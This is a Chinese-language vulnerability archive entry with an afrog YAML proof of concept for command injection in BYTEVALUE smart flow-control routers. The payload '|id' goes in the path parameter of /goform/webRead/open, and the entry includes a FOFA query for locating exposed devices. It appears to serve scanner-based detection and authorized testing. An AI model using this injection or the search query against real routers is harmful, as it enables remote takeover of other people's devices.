---
title: 'bytevalue-webread-rce: 百为智能流控路由器命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: bytevalue-webread-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bytevalue-webread-rce.yaml
biupoc_url: https://poc.biu.life/ti/4NvRle3wp_kzYEeQgMY9rGbEQKcugd0Msnmd1CqBn3VaO4TKy4pWcUPRogaFakwdIuZSSfVz3jeK2N124wEXborFCJYff27PFn82I2UGnjnyO-Y_ZjNY4ns
references:
- https://blog.csdn.net/weixin_43567873/article/details/137347152
- https://cn-sec.com/archives/2473299.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%99%BE%E4%B8%BA%E9%80%9A%E8%BE%BE%20%E6%99%BA%E8%83%BD%E6%B5%81%E6%8E%A7%E8%B7%AF%E7%94%B1%E5%99%A8%20open%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2258990.html
- https://www.ddpoc.com/DVB-2023-5276.html
- https://cn-sec.com/archives/2255854.html
- https://cn-sec.com/archives/2251914.html
- https://cn-sec.com/archives/2275085.html
---

# bytevalue-webread-rce: 百为智能流控路由器命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4NvRle3wp_kzYEeQgMY9rGbEQKcugd0Msnmd1CqBn3VaO4TKy4pWcUPRogaFakwdIuZSSfVz3jeK2N124wEXborFCJYff27PFn82I2UGnjnyO-Y_ZjNY4ns) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：bytevalue-webread-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

百为智能流控路由器/goform/webRead/open 路由的 ?path 参数存在有回显的命令注入漏洞。攻击者可通过该漏洞在服务器端执行命令，写入后门，获取服务器权限，从而获取路由器权限。fofa: title="BYTEVALUE 智能流控路由器"

## PoC

```yaml
id: bytevalue-webread-rce

info:
  name: 百为智能流控路由器命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    百为智能流控路由器/goform/webRead/open 路由的 ?path 参数存在有回显的命令注入漏洞。攻击者可通过该漏洞在服务器端执行命令，写入后门，获取服务器权限，从而获取路由器权限。
    fofa: title="BYTEVALUE 智能流控路由器"
  reference:
    - https://mp.weixin.qq.com/s/h0hUSZbjM15ehEfRqcb5eQ
  tags: bytevalue,rce
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /goform/webRead/open/?path=|id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_bytevalue-webread-rce-百为智能流控路由器命令执行.yaml`](../../pocs/2025/2025_bytevalue-webread-rce-百为智能流控路由器命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bytevalue-webread-rce.yaml
- https://blog.csdn.net/weixin_43567873/article/details/137347152
- https://cn-sec.com/archives/2473299.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%99%BE%E4%B8%BA%E9%80%9A%E8%BE%BE%20%E6%99%BA%E8%83%BD%E6%B5%81%E6%8E%A7%E8%B7%AF%E7%94%B1%E5%99%A8%20open%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2258990.html
- https://www.ddpoc.com/DVB-2023-5276.html
- https://cn-sec.com/archives/2255854.html
- https://cn-sec.com/archives/2251914.html
- https://cn-sec.com/archives/2275085.html
